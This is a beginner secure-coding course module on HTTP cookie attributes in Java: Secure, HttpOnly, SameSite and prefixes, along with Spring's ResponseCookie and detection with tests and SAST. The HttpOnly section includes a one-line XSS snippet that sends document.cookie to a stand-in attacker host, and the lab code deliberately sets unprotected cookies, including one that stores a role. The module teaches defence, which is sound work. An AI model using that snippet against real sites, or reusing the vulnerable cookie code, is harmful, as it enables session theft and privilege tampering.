# HTTP Cookie Security with Java

Course: SJD-100, Module 05 · Level 100 (beginner; every term is defined)

Modules 01-04 built the foundation: the secure-coding mindset and trust
boundaries (01), keeping secrets out of errors and logs (02), validating
untrusted *input* (03), and encoding untrusted *output* so it cannot break out
of its context (04). This module is about one specific thing a web app sends
*out*: the **Set-Cookie** response header. A cookie is data the server asks the
browser to store and send back. Get its attributes wrong and you hand attackers
a session to steal, a request to forge, or a secret to read off the wire.

This module is deliberately narrow. It covers the **cookie attributes** and how
to set them correctly in Java. Full **web session management** (how sessions are
created, rotated, invalidated, fixation) is Module 07, and **CSRF** gets deeper
treatment later; here we only meet them far enough to explain what each cookie
attribute defends against.

## Learning objectives

By the end of this module you should be able to:

1. Explain what a cookie is, how the `Set-Cookie` / `Cookie` header exchange
   works, and read the attributes on a `Set-Cookie` line.
2. State what each security attribute does and what it defends against:
   **`Secure`** (CWE-614), **`HttpOnly`** (CWE-1004), and **`SameSite`**
   (`Lax`/`Strict`/`None`, CWE-1275).
3. Scope a cookie correctly with **`Domain`**, **`Path`**, **`Max-Age`/`Expires`**,
   and the **`__Host-`** / **`__Secure-`** cookie **prefixes**.
4. Set cookies safely in Java: recognise the limitation of the Jakarta Servlet
   `Cookie` API (no `SameSite`) and use Spring's `ResponseCookie` instead.
5. Explain why sensitive data (identity, roles, secrets) must **not** live in a
   cookie value, and what to store instead (an opaque session id).
6. Inspect `Set-Cookie` headers and prove, with a test, that a cookie carries
   the right protections.

## Background

### Vocabulary (100-level)

- **Cookie:** a small named value a server tells the browser to store, with the
  `Set-Cookie` response header, and which the browser then sends back on later
  requests to that site in the `Cookie` request header. Cookies are how a
  stateless protocol (HTTP) remembers who you are between requests.
- **Session cookie / session id:** the most security-critical cookie. It holds
  an **opaque identifier** — a random, meaningless token — that the server maps
  to your logged-in session on its side. Whoever holds this value *is* you to
  the server, so it must be protected like a password.
- **`Set-Cookie` header:** the response header that creates or updates a cookie,
  e.g. `Set-Cookie: SID=abc123; Path=/; Secure; HttpOnly; SameSite=Lax`. The
  parts after the `name=value` pair are **attributes**.
- **XSS (Cross-Site Scripting):** attacker JavaScript running in your page's
  origin (Module 04). If it can read a session cookie, it can steal the session.
- **CSRF (Cross-Site Request Forgery):** a malicious site causing *your* browser
  to send an authenticated request to a site you are logged into, relying on the
  browser attaching your cookies automatically.
- **Origin / site:** the browser's security units. An **origin** is
  scheme + host + port (`https://app.example.com:443`); a **site** is roughly the
  registrable domain (`example.com`). `SameSite` reasons about *site*; the
  `__Host-` prefix reasons about *origin/host*.
- **CWE (Common Weakness Enumeration):** the public catalogue of weakness types.
  Three matter here: **CWE-614** (sensitive cookie without the `Secure`
  attribute), **CWE-1004** (sensitive cookie without `HttpOnly`), **CWE-1275**
  (sensitive cookie with an improper/missing `SameSite`).

### How a cookie travels

```
  BROWSER                                   SERVER (your Java app)
     |                                           |
     |  POST /login  (username, password)        |
     | ----------------------------------------> |
     |                                           |  create session,
     |                                           |  mint opaque id
     |  200 OK                                   |
     |  Set-Cookie: __Host-SID=9fA...; Secure;   |
     |              HttpOnly; SameSite=Lax;       |
     | <---------------------------------------- |  Path=/; Max-Age=1800
     |  (browser stores the cookie)              |
     |                                           |
     |  GET /account                             |
     |  Cookie: __Host-SID=9fA...                |  browser attaches it
     | ----------------------------------------> |  automatically
     |                                           |  look id up -> it's Alice
```

The server controls exactly one thing here: the attributes on the `Set-Cookie`
line. Those attributes are the whole subject of this module.

### The three threats, and the attribute that stops each

| Threat | What happens | Attribute that defends |
|--------|--------------|------------------------|
| **Theft via XSS** | Injected JS reads `document.cookie` and exfiltrates the session id | **`HttpOnly`** hides the cookie from JavaScript |
| **Theft via insecure transport** | Cookie sent over plain HTTP is read by a network attacker | **`Secure`** sends it only over HTTPS |
| **CSRF** | Another site makes your browser send the cookie on a forged request | **`SameSite`** withholds it on cross-site requests |

No single attribute is enough; a hardened cookie sets all three.

## Technique walkthroughs

Each walkthrough shows the **vulnerable** pattern, the **risk**, and the
**secure fix**, against the lab app in `lab/cookie-security-app`. The app's
`/login` endpoint ships setting cookies the wrong way; you harden it.

### 1. Setting a cookie in Java, and the Servlet API's blind spot

**Vulnerable.** The shipped controller uses the Jakarta Servlet `Cookie` API:

```java
Cookie session = new Cookie("SID", sessionId);
session.setPath("/");
response.addCookie(session);                 // no HttpOnly, no Secure, no SameSite
```

`new Cookie(...)` defaults to **none** of the protections. `setSecure(true)` and
`setHttpOnly(true)` exist — but there is **no `setSameSite` method** on the
servlet `Cookie` at all. This is a real API limitation worth remembering: you
cannot set `SameSite` through the classic servlet `Cookie` object. People work
around it by writing the `Set-Cookie` header string by hand, which is
error-prone.

**Secure fix.** Use Spring's `org.springframework.http.ResponseCookie`, which
builds the whole header, `SameSite` included, and add it as a header:

```java
ResponseCookie session = ResponseCookie.from("__Host-SID", sessionId)
        .httpOnly(true)
        .secure(true)
        .sameSite("Lax")
        .path("/")
        .maxAge(Duration.ofMinutes(30))
        .build();
return ResponseEntity.ok()
        .header(HttpHeaders.SET_COOKIE, session.toString())
        .body("logged in");
```

(If you are on plain servlets with no Spring, the equivalent is to build the
`Set-Cookie` string yourself and call
`response.addHeader("Set-Cookie", "...; SameSite=Lax")`, or use a servlet
container new enough to expose a `SameSite` cookie attribute via configuration.)

### 2. Missing `HttpOnly` — theft via XSS (CWE-1004)

**Vulnerable.** The session cookie has no `HttpOnly`, so page JavaScript can
read it:

```js
// attacker script injected via an XSS hole (Module 04)
new Image().src = "https://evil.example/st=" + document.cookie;
```

**Why it is a risk.** A session id in `document.cookie` is one line of injected
JavaScript away from the attacker's server. `HttpOnly` tells the browser to keep
the cookie out of all script APIs, so even a successful XSS cannot read it. It
does **not** fix the XSS (do that with output encoding, Module 04) — it limits
the blast radius so one cookie theft is off the table.

**Secure fix.** `.httpOnly(true)` (above). A cookie that scripts never need —
and a session id is exactly that — should always be `HttpOnly`.

### 3. Missing `Secure` — theft over plain HTTP (CWE-614)

**Vulnerable.** Without `Secure`, the browser sends the cookie on **any**
request to the host, including `http://` ones. A network attacker (open Wi-Fi, a
malicious proxy) reads the session id off the wire; an attacker can also force a
victim's browser to make a plain-HTTP request to plant or leak the cookie.

**Why it is a risk.** TLS protects data in transit only if the cookie is
actually confined to TLS. `Secure` is that confinement: the browser refuses to
attach the cookie to a non-HTTPS request.

**Secure fix.** `.secure(true)`. Note the local-testing wrinkle below.

> **`Secure` and localhost.** The `Secure` attribute means "HTTPS only", so over
> plain `http://localhost:8080` a browser will not store/send the cookie. For
> this lab the **success condition is the attribute being present in the header**,
> which the JUnit test checks without needing TLS. To watch a browser actually
> enforce it, run the app over HTTPS locally (a self-signed cert, or a tool like
> `mkcert`) and browse `https://localhost:8443`. Modern browsers also treat
> `localhost` as a secure context for many purposes, but do not rely on that for
> the `Secure`/`__Host-` rules — test over real HTTPS.

### 4. Missing `SameSite` — CSRF (CWE-1275)

**Vulnerable.** With no `SameSite`, the browser attaches the cookie even when the
request originates from another site. That is the ingredient CSRF needs: a page
on `evil.example` submits a hidden form to `app.example/transfer`, and the
browser helpfully includes your session cookie.

**Why it is a risk.** The forged request is fully authenticated because the
cookie rode along automatically. `SameSite` controls this:

- **`Strict`** — the cookie is sent only when the request originates from the
  same site. Strongest, but it means following a link *to* your site from
  elsewhere arrives logged-out (the first request carries no cookie).
- **`Lax`** — the cookie is withheld on cross-site **sub-requests** (forms,
  `fetch`, images) but **sent** on top-level navigations the user initiates
  (clicking a link). This blocks the classic CSRF form-POST while keeping links
  working. It is the sensible default for a session cookie, and most browsers now
  treat *absent* `SameSite` as `Lax`-ish — but do not depend on defaults; set it.
- **`None`** — the cookie is sent cross-site. Required for legitimate
  cross-site use (e.g. an embedded widget), and **only valid together with
  `Secure`**. `SameSite=None` without `Secure` is rejected by browsers.

**Secure fix.** `.sameSite("Lax")` for a first-party session cookie.
`SameSite` is a strong *defence-in-depth* layer against CSRF, not a complete
replacement for anti-CSRF tokens; the deeper treatment is a later module.

### 5. `Domain`, `Path`, and lifetime — scope the cookie tightly

- **`Domain`** — which hosts get the cookie. **Omit it** and the cookie is
  *host-only* (sent only to the exact host that set it). Set
  `Domain=example.com` and it is shared with **every** subdomain
  (`app.`, `blog.`, `legacy.`...), widening the attack surface to the weakest
  subdomain. Prefer host-only: do not set `Domain` unless you truly need
  sharing.
- **`Path`** — the URL path prefix the cookie applies to. `Path=/` is normal;
  `Path` is a scoping convenience, **not** a security boundary (pages under
  different paths in the same origin can still reach each other).
- **`Max-Age` / `Expires`** — how long the browser keeps the cookie. **`Max-Age`**
  is seconds-from-now (preferred; `Expires` is an absolute date, clock-dependent).
  With neither, the cookie is a **session cookie** that lasts until the browser
  is closed — but browsers that restore tabs keep it far longer. Give session
  cookies a **bounded, short** `Max-Age` so a stolen cookie expires.

### 6. Cookie prefixes — make the browser enforce scope (`__Host-`, `__Secure-`)

Attributes are promises the server makes; **prefixes** make the browser *refuse*
a cookie that breaks the promise. The magic is entirely in the name:

- **`__Secure-`** — the browser accepts the cookie only if it has the `Secure`
  attribute and was set over HTTPS.
- **`__Host-`** — stricter: `Secure`, set over HTTPS, **`Path=/`**, and **no
  `Domain`** (so it is locked to the exact host). This is the gold standard for a
  session cookie: it cannot be overwritten by a subdomain or a plain-HTTP
  response.

```java
ResponseCookie.from("__Host-SID", sessionId)
        .secure(true).path("/")          // required by __Host-
        /* no .domain(...) */            // forbidden by __Host-
        .httpOnly(true).sameSite("Lax").maxAge(Duration.ofMinutes(30)).build();
```

If you name a cookie `__Host-...` but forget `Secure`, or add a `Domain`, the
browser silently drops it — a good failure, caught immediately in testing.

### 7. Never put sensitive data in a cookie value

**Vulnerable.** The shipped app stores identity and role in a cookie:

```java
Cookie profile = new Cookie("profile", "email=" + username + "@example.com;role=admin");
response.addCookie(profile);
```

**Why it is a risk.** A cookie value is visible to the user, to any script if not
`HttpOnly`, to anyone on the wire if not `Secure`, and — crucially — is
**attacker-modifiable**. `role=admin` sitting in a cookie is a privilege the
client can simply rewrite. Cookies are **not** a trust boundary you control
once they leave the server (Module 01): treat every returning cookie as
untrusted input.

**Secure fix.** Put only an **opaque session id** in the cookie and keep the
real data server-side, keyed by that id:

```java
String sessionId = randomOpaqueToken();          // meaningless to the client
profiles.put(sessionId, "email=...;role=admin");  // server-side store
// cookie carries ONLY sessionId
```

If you genuinely must store state client-side (e.g. a stateless token), it must
be **signed** (and encrypted if it holds anything private) so tampering is
detected — that is the territory of session tokens/JWTs in later modules, not a
plain cookie value.

## Tools reference

| Tool | Purpose | One-line example |
|------|---------|------------------|
| Temurin JDK 21 (LTS) | Pinned Java runtime/compiler | `java -version` → `21.x` |
| Apache Maven 3.9.x | Build and test runner | `mvn test` |
| Spring Boot 3.3.4 | Pinned web framework (Spring 6.1, Servlet 6.0) | `mvn spring-boot:run` |
| `ResponseCookie` (Spring) | Build a `Set-Cookie` incl. `SameSite` | `ResponseCookie.from("__Host-SID", id).httpOnly(true)...` |
| Jakarta Servlet `Cookie` | The classic API (no `SameSite`) | `new Cookie("SID", id); c.setSecure(true);` |
| MockMvc (spring-boot-starter-test) | Assert `Set-Cookie` header contents | `result.getResponse().getHeaders("Set-Cookie")` |
| `curl -i` | Read raw `Set-Cookie` headers | `curl -i -X POST localhost:8080/login -d username=alice` |
| SpotBugs 4.8.5 + FindSecBugs 1.13.0 | SAST for missing `Secure`/`HttpOnly` | `mvn spotbugs:check` |

## Common pitfalls

- **Relying on the servlet `Cookie` for `SameSite`.** It has no setter for it.
  Use `ResponseCookie` (Spring) or write the header string yourself.
- **Setting `SameSite=None` without `Secure`.** Browsers reject it outright; the
  cookie is dropped. `None` always pairs with `Secure`.
- **Setting a broad `Domain`.** `Domain=example.com` shares the cookie with every
  subdomain, including a vulnerable one. Omit `Domain` for host-only scope.
- **Trusting `Path` as a security boundary.** It is not; same-origin pages across
  paths can still interfere. Use it for tidiness, not isolation.
- **Treating `Secure`-on-localhost as broken.** Over plain HTTP a browser will
  not send a `Secure` cookie — that is correct behaviour. Test over HTTPS.
- **Forgetting `__Host-` constraints.** A `__Host-` cookie with a `Domain`, or
  without `Secure`/`Path=/`, is silently dropped by the browser.
- **Putting identity/roles in the cookie.** The client can edit it. Store an
  opaque id; keep data server-side.
- **Leaving session cookies with no lifetime.** Give them a short, bounded
  `Max-Age` so a stolen cookie does not live forever.

## Detection and mitigation

This is a defensive course: the goal is to *find and fix* missing cookie
protections, not merely to know they exist. Four complementary techniques.

**1. Inspect the `Set-Cookie` headers directly.** The attributes are right there
in the response. Read them with `curl -i` or the browser dev-tools
(Network → a response → Headers, or Application → Cookies):

```bash
curl -i -X POST http://localhost:8080/login -d username=alice | grep -i '^set-cookie'
# vulnerable:  Set-Cookie: SID=sess-1f3c; Path=/
# hardened:    Set-Cookie: __Host-SID=9fA...; Path=/; Max-Age=1800; Secure; HttpOnly; SameSite=Lax
```

Check each sensitive cookie for `HttpOnly`, `Secure`, a sane `SameSite`, no
over-broad `Domain`, a bounded `Max-Age`, and — ideally — a `__Host-` name. In
this lab a JUnit test (`SetCookieHeaderTest`) encodes exactly these checks as the
success condition, so a regression fails the build.

**2. Security headers that back cookies up.** Cookie attributes work alongside
response headers set elsewhere in the app/proxy:

- **HSTS** (`Strict-Transport-Security`) forces the whole site to HTTPS, so the
  `Secure` cookie is never even tempted onto plain HTTP.
- **CSP** (`Content-Security-Policy`, Module 04) reduces the chance of the XSS
  that `HttpOnly` is the backstop for.

These are defence in depth around the same goal; configuring them in Spring is
touched on in Module 06 (security misconfiguration).

**3. SAST (Static Application Security Testing).** The lab pins
**SpotBugs + FindSecBugs**. It reads bytecode and flags cookies set via the
Servlet API without protection:

```bash
mvn spotbugs:check     # fails the build on findings
mvn spotbugs:gui       # opens the findings viewer
```

FindSecBugs raises **`INSECURE_COOKIE`** (missing `Secure`, **CWE-614**) and
**`HTTPONLY_COOKIE`** (missing `HttpOnly`, **CWE-1004**) on the shipped
`new Cookie(...)` code. It does **not** reliably flag a missing **`SameSite`**
(**CWE-1275**) — there is no suspicious API call to recognise, just an absent
attribute — which is the same lesson as Module 01: SAST catches mechanical
patterns, human review and tests catch the rest.

**4. The CWEs to know, and their fixes.**

| CWE | Weakness | Fix in this module |
|-----|----------|--------------------|
| **CWE-614** | Sensitive cookie without the `Secure` attribute | `.secure(true)`; serve over HTTPS; use `__Secure-`/`__Host-`. |
| **CWE-1004** | Sensitive cookie without `HttpOnly` | `.httpOnly(true)` on every cookie scripts don't need. |
| **CWE-1275** | Sensitive cookie with improper/missing `SameSite` | `.sameSite("Lax")` (or `Strict`); `None` only with `Secure`. |

Wire the checks into the SDLC (Module 01's "shift left"): the `curl | grep`
inspection and `mvn spotbugs:check` run in CI, and the `Set-Cookie` assertions in
`SetCookieHeaderTest` fail the build the moment a cookie loses a protection.

## Key takeaways

- A cookie is an *output* on a trust boundary; its security lives entirely in the
  `Set-Cookie` attributes, which are the only part the server controls.
- Harden every sensitive cookie with all three: `HttpOnly` (XSS theft),
  `Secure` (transport theft), `SameSite` (CSRF).
- Scope tightly: omit `Domain` (host-only), use `Path=/`, set a short `Max-Age`,
  and prefer a `__Host-` name so the *browser* enforces the scope.
- The classic servlet `Cookie` API cannot set `SameSite`; use Spring's
  `ResponseCookie` (or build the header string yourself).
- Never store identity, roles or secrets in a cookie value — the client can read
  and edit it. Store an opaque session id; keep data server-side.
- Prove it: inspect `Set-Cookie` with `curl -i`, run SAST, and keep a test that
  asserts the attributes so a regression fails the build.

## Further reading

- MDN: *Using HTTP cookies* and the `Set-Cookie` reference
  (https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies).
- RFC 6265 *HTTP State Management Mechanism* and the `SameSite` / cookie-prefix
  updates in the IETF `draft-ietf-httpbis-rfc6265bis` work.
- OWASP Cheat Sheet Series: *Session Management* and *CSRF Prevention*
  (https://cheatsheetseries.owasp.org/).
- CWE-614, CWE-1004, CWE-1275 (https://cwe.mitre.org/).
- Spring Framework docs: `ResponseCookie`
  (https://docs.spring.io/spring-framework/reference/).
- FindSecBugs bug patterns: `INSECURE_COOKIE`, `HTTPONLY_COOKIE`
  (https://find-sec-bugs.github.io/bugs.htm).
